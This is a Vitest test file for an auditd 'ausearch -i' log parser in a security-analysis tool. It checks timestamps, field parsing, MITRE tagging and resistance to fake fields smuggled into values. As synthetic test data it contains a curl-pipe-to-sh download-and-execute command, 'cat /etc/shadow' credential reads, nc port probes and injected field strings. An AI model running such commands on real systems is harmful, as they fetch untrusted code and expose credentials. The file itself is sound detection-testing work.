import { describe, it, expect } from "vitest";
import { parseAuditdLog, parseAuditdLogGated } from "../../src/analysis/auditdImport.js";
import { canonicalConformanceIssues } from "../../src/analysis/canonicalEvent.js";
import { fakeLedger } from "../helpers/logLedgerFixtures.js";

// #4237: `ausearch -i` prints a local date and time in the header and every value without quotes. All
// records here are synthetic: invented machines and accounts, documentation addresses.

const STAMP = "03/21/26 08:15:30.250:7001";
const rec = (type: string, body: string, stamp = STAMP, node = "") =>
  `${node ? `node=${node} ` : ""}type=${type} msg=audit(${stamp}) : ${body} `;
const syscall = (call: string, extra = "", stamp = STAMP, node = "") =>
  rec(
    "SYSCALL",
    `arch=x86_64 syscall=${call} success=yes exit=0 a0=0x5 a1=0x7ffe a2=0x10 a3=0x0 items=2 ppid=410 pid=411 auid=dana uid=dana gid=dana tty=pts1 ses=4 ${extra}`,
    stamp,
    node,
  );
const signIn = (acct: string, res = "failed", stamp = STAMP) =>
  rec(
    "USER_LOGIN",
    `pid=900 uid=root auid=unset ses=unset msg='op=login acct=${acct} exe=/usr/sbin/sshd hostname=? addr=203.0.113.9 terminal=ssh res=${res}'`,
    stamp,
  );
const sudo = (cmd: string, exe = " exe=/usr/bin/sudo") =>
  rec(
    "USER_CMD",
    `pid=500 uid=dana auid=dana ses=4 msg='cwd=/srv/work cmd=${cmd}${exe} terminal=pts/1 res=success'`,
  );
const parse = (...lines: string[]) => parseAuditdLog(lines.join("\n"));
const only = (...lines: string[]) => {
  const { events } = parse(...lines);
  expect(events).toHaveLength(1);
  return events[0];
};
const iocs = (type: string, ...lines: string[]) =>
  parse(...lines)
    .iocs.filter((i) => i.type === type)
    .map((i) => i.value);

describe("ausearch -i: one event from its records (#4237)", () => {
  const SCRIPT = "curl http://198.51.100.7/x | sh";
  const readable = [
    "----",
    rec("PROCTITLE", `proctitle=bash -c ${SCRIPT}`),
    rec("PATH", "item=0 name=/usr/bin/bash inode=77 dev=08:01 mode=file,755 ouid=root nametype=NORMAL"),
    rec("CWD", "cwd=/srv/work"),
    rec("EXECVE", `argc=3 a0=bash a1=-c a2=${SCRIPT}`),
    syscall("execve", "comm=bash exe=/usr/bin/bash key=(null)"),
    "----",
  ];
  const at = "msg=audit(1774080930.250:7001):";
  const raw = [
    `type=SYSCALL ${at} arch=c000003e syscall=59 success=yes exit=0 pid=411 auid=1000 uid=1000 tty=pts1 comm="bash" exe="/usr/bin/bash" key=(null)`,
    `type=EXECVE ${at} argc=3 a0="bash" a1="-c" a2=${Buffer.from(SCRIPT).toString("hex").toUpperCase()}`,
    `type=PATH ${at} item=0 name="/usr/bin/bash" inode=77 nametype=NORMAL`,
  ];

  it("keeps the whole command and grades it like the raw records", () => {
    const e = only(...readable);
    const r = only(...raw);
    expect(e.timestamp).toBe("2026-03-21T08:15:30.250Z");
    expect(e.timestamp).toBe(r.timestamp);
    expect(e.canonical?.process?.commandLine).toBe(`bash -c ${SCRIPT}`);
    expect(e.canonical?.process?.commandLine).toBe(r.canonical?.process?.commandLine);
    expect([e.severity, e.mitreTechniques]).toEqual([r.severity, r.mitreTechniques]);
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toEqual(expect.arrayContaining(["T1059.004", "T1105"]));
    expect(parse(...readable)).toMatchObject({ format: "auditd", total: 1, dropped: 0, untimed: 0 });
  });

  it("keeps a sudo command whole, with and without the program field of newer versions", () => {
    for (const line of [sudo("cat /etc/shadow"), sudo("cat /etc/shadow", "")]) {
      const e = only(line);
      expect(e.canonical?.process?.commandLine).toBe("cat /etc/shadow");
      expect(e.severity).toBe("Medium");
      expect(e.mitreTechniques).toContain("T1003.008");
    }
  });

  it("keeps an account name with a space in a refused sign-in", () => {
    const e = only(signIn("(invalid user)"));
    expect(e.canonical?.account?.id).toBe("(invalid user)");
    expect([e.severity, e.srcIp]).toEqual(["Medium", "203.0.113.9"]);
    expect(e.mitreTechniques).toContain("T1110");
  });

  it("takes off the quotes that old versions leave around a name", () => {
    const e = only(signIn('"dana"').replace("exe=/usr/sbin/sshd", 'exe="/usr/sbin/sshd"'));
    expect(e.canonical?.account?.id).toBe("dana");
    expect(e.canonical?.process?.executable).toBe("/usr/sbin/sshd");
  });

  it("reads the printed socket address of a watched connection", () => {
    for (const fam of ["saddr_fam", "fam"]) {
      const e = only(
        rec("SOCKADDR", `saddr={ ${fam}=inet laddr=203.0.113.10 lport=443 }`),
        syscall("connect", "comm=curl exe=/usr/bin/curl key=net"),
      );
      expect([e.dstIp, e.port, e.srcIp]).toEqual(["203.0.113.10", 443, undefined]);
    }
    const v6 = only(
      rec("SOCKADDR", "saddr={ saddr_fam=inet6 laddr=2001:db8::10 lport=8443 }"),
      syscall("connect", "comm=curl exe=/usr/bin/curl key=net"),
    );
    expect([v6.dstIp, v6.port]).toEqual(["2001:db8::10", 8443]);
  });

  it("takes no address from a socket path", () => {
    const lines = [
      rec("SOCKADDR", "saddr={ saddr_fam=local path=/tmp/{ saddr_fam=inet laddr=198.51.100.66 lport=1 } }"),
      syscall("connect", "comm=app exe=/opt/app key=net"),
    ];
    expect(only(...lines).dstIp).toBeUndefined();
    expect(iocs("ip", ...lines)).toEqual([]);
  });

  it("names the target of a failed program start, whose exit value holds spaces", () => {
    const e = only(
      rec("PATH", "item=0 name=/opt/tool inode=0 dev=00:00 nametype=UNKNOWN"),
      rec(
        "SYSCALL",
        "arch=x86_64 syscall=execve success=no exit=ENOENT(No such file or directory) pid=9 uid=dana comm=bash exe=/usr/bin/bash key=(null)",
      ),
    );
    expect(e.description).toContain("target=/opt/tool");
    expect(e.description).toContain("res=failed");
  });

  it("reads the machine in front of the record, and a result after a key with a space", () => {
    const e = only(rec("USER_START", "pid=1 uid=root msg='op=login res=success'", STAMP, "web01"));
    expect(e.asset).toBe("web01");
    const change = only(rec("CONFIG_CHANGE", "auid=root op=remove_rule key=pay roll list=exit res=no"));
    expect(change.description).toContain("res=failed");
    expect(change.description).toContain("key=pay roll");
  });

  it("reads a record type the tool has no name for", () => {
    expect(parse(rec("UNKNOWN[1334]", "prog-id=5 op=LOAD"))).toMatchObject({ format: "auditd", total: 1 });
  });
});

describe("ausearch -i: words of a value are not fields (#4237)", () => {
  const FAKE = "addr=198.51.100.66 res=failed node=web02 exe=/bin/x uid=eve key=k1";

  it("in a command", () => {
    const lines = [
      rec("PROCTITLE", `proctitle=echo ${FAKE}`),
      rec("EXECVE", `argc=2 a0=echo a1=${FAKE}`),
      syscall("execve", "comm=echo exe=/usr/bin/echo key=(null)"),
    ];
    const e = only(...lines);
    expect(e.canonical?.process?.commandLine).toBe(`echo ${FAKE}`);
    expect(e.canonical?.process?.executable).toBe("/usr/bin/echo");
    expect(e.canonical?.account?.id).toBe("dana");
    expect(e.canonical?.event.outcome).not.toBe("failed");
    expect([e.srcIp, e.dstIp, e.asset]).toEqual([undefined, undefined, undefined]);
    expect(e.description).not.toMatch(/ key=k1$| @ web02/);
    expect(iocs("ip", ...lines)).toEqual([]);
    expect(iocs("process", ...lines)).toEqual(["echo"]);
  });

  it("in an account name", () => {
    const acct = "bob addr=198.51.100.1 res=success exe=/bin/x hostname=evil.example.com";
    const e = only(signIn(acct));
    expect(e.canonical?.account?.id).toBe(acct);
    expect([e.srcIp, e.severity]).toEqual(["203.0.113.9", "Medium"]);
    expect(e.canonical?.event.outcome).toBe("failed");
    expect(iocs("ip", signIn(acct))).toEqual(["203.0.113.9"]);
    expect(iocs("domain", signIn(acct))).toEqual([]);
  });

  it("in a sudo command", () => {
    const cmd = "sh -c echo ' exe=/bin/y terminal=t res=failed; cat /etc/shadow";
    const e = only(sudo(cmd));
    expect(e.canonical?.process?.commandLine).toBe(cmd);
    expect(e.canonical?.process?.executable).toBe("/usr/bin/sudo");
    expect(e.canonical?.event.outcome).not.toBe("failed");
    expect(e.mitreTechniques).toContain("T1003.008");
  });

  it("in a file name, also when the file does not exist", () => {
    const name = "/srv/a addr=198.51.100.66 node=web02";
    for (const tail of ["inode=9 dev=08:01 ouid=root nametype=CREATE", "nametype=UNKNOWN"]) {
      const lines = [
        rec("PATH", `item=0 name=${name} ${tail}`),
        syscall("openat", "comm=touch exe=/usr/bin/touch key=watch"),
      ];
      const e = only(...lines);
      expect(e.canonical?.file?.path).toBe(name);
      expect([e.srcIp, e.asset]).toEqual([undefined, undefined]);
      expect(iocs("ip", ...lines)).toEqual([]);
    }
  });

  it("in a process name, and in typed text", () => {
    const e = only(syscall("openat", "comm=a addr=192.0.2.66 exe=/opt/a key=watch"));
    expect(e.srcIp).toBeUndefined();
    const typed = only(rec("TTY", 'tty pid=7 uid=dana major=136 minor=1 comm=bash data="x addr=192.0.2.66"'));
    expect(typed.srcIp).toBeUndefined();
  });

  it("stays fast on a very long command", () => {
    const text = " exe= a1= terminal= res= acct=".repeat(35_000);
    const t0 = performance.now();
    parse(sudo(text), rec("EXECVE", `argc=2 a0=echo a1=${text}`, "03/21/26 08:15:31.000:7002"), signIn(text));
    expect(performance.now() - t0).toBeLessThan(3000);
  });
});

describe("ausearch -i: the date order of the file (#4237)", () => {
  const on = (date: string, serial = 1) =>
    signIn(`user${serial}`, "failed", `${date} 08:15:30.250:${serial}`);
  const times = (...dates: string[]) =>
    parseAuditdLog(dates.map((d, i) => on(d, i + 1)).join("\n"), { aggregate: false }).events.map(
      (e) => e.timestamp,
    );

  it.each([
    ["03/21/26", "2026-03-21"],
    ["03/21/2026", "2026-03-21"],
    ["21/03/26", "2026-03-21"],
    ["21/03/2026", "2026-03-21"],
    ["05.03.2026", "2026-03-05"],
    ["05.03.26", "2026-03-05"],
    ["05-03-26", "2026-03-05"],
    ["2026-03-05", "2026-03-05"],
    ["12/12/2025", "2025-12-12"],
    ["12/12/25", "2025-12-12"],
  ])("reads %s", (printed, day) => {
    expect(times(printed)).toEqual([`${day}T08:15:30.250Z`]);
  });

  it("keeps a row without a time when the order is not clear, and counts it", () => {
    const r = parse(on("05/03/26"));
    expect(r.events.map((e) => e.timestamp)).toEqual([""]);
    expect(r).toMatchObject({ total: 1, untimed: 1, localClock: false });
    expect(r.events[0].canonical?.time).toMatchObject({
      observed: "05/03/26 08:15:30.250",
      normalized: "",
      clockConfidence: "unknown",
    });
  });

  it("takes the order from another date of the file", () => {
    expect(times("05/03/26", "21/03/26").sort()).toEqual([
      "2026-03-05T08:15:30.250Z",
      "2026-03-21T08:15:30.250Z",
    ]);
    expect(times("05/03/26", "03/21/26").sort()).toEqual([
      "2026-03-21T08:15:30.250Z",
      "2026-05-03T08:15:30.250Z",
    ]);
  });

  it("gives only the clear dates a time when the file holds both orders", () => {
    expect(times("05/03/26", "21/03/26", "03/22/26").sort()).toEqual([
      "",
      "2026-03-21T08:15:30.250Z",
      "2026-03-22T08:15:30.250Z",
    ]);
  });

  it("keeps a row without a time for a date form it does not know, or a day that does not exist", () => {
    expect(times("21Mar2026")).toEqual([""]);
    expect(times("2026-02-31")).toEqual([""]);
  });

  it("keeps two unclear days with one serial number apart", async () => {
    const text = [on("05/03/26", 9), on("06/03/26", 9)].join("\n");
    expect(parseAuditdLog(text).total).toBe(2);
    const first = fakeLedger();
    const r = await parseAuditdLogGated(text, { recordLedger: first.ledger });
    expect(r.events.reduce((n, e) => n + (e.count ?? 1), 0)).toBe(2);
    expect(first.keys().size).toBe(2);
    const again = await parseAuditdLogGated(text, { recordLedger: fakeLedger(first.keys()).ledger });
    expect(again).toMatchObject({ events: [], dropped: 0 });
  });

  it("identifies a dated event by its time and serial number, like a raw one", async () => {
    const a = fakeLedger();
    await parseAuditdLogGated(on("03/21/26", 9), { recordLedger: a.ledger });
    expect(a.seen.map((s) => [s.key, s.hashIdentified])).toEqual([
      [`log:auditd||${Date.parse("2026-03-21T08:15:30.250Z")}:9`, false],
    ]);
  });
});

describe("ausearch -i: the clock of the row (#4237)", () => {
  const LOCAL = { timezone: "unknown (host local clock)", clockConfidence: "inferred" };

  it("is marked as local, and a raw record stays UTC", () => {
    const readable = parse(signIn("dana"));
    expect(readable.localClock).toBe(true);
    expect(readable.events[0].canonical?.time).toMatchObject({
      ...LOCAL,
      observed: "03/21/26 08:15:30.250",
      normalized: "2026-03-21T08:15:30.250Z",
      precision: "millisecond",
    });
    const raw = parse(
      "type=USER_LOGIN msg=audit(1774080930.250:7001): pid=9 uid=0 msg='op=login res=failed'",
    );
    expect(raw).toMatchObject({ localClock: false, untimed: 0 });
    expect(raw.events[0].canonical?.time).toMatchObject({ timezone: "UTC", clockConfidence: "recorded" });
  });

  it("is marked on a port-test summary too", () => {
    const tests = [22, 80, 443].map((port, i) =>
      rec(
        "EXECVE",
        `argc=5 a0=nc a1=-z a2=-w1 a3=192.0.2.8 a4=${port}`,
        `03/21/26 08:15:3${i}.000:${80 + i}`,
      ),
    );
    const e = only(...tests);
    expect(e.description).toContain("Port tests:");
    expect(e.canonical?.time).toMatchObject(LOCAL);
  });

  it("gives a conforming envelope with and without a time", () => {
    for (const line of [signIn("dana"), signIn("dana", "failed", "05/03/26 08:15:30.250:9")])
      expect(canonicalConformanceIssues(only(line).canonical)).toEqual([]);
  });
});
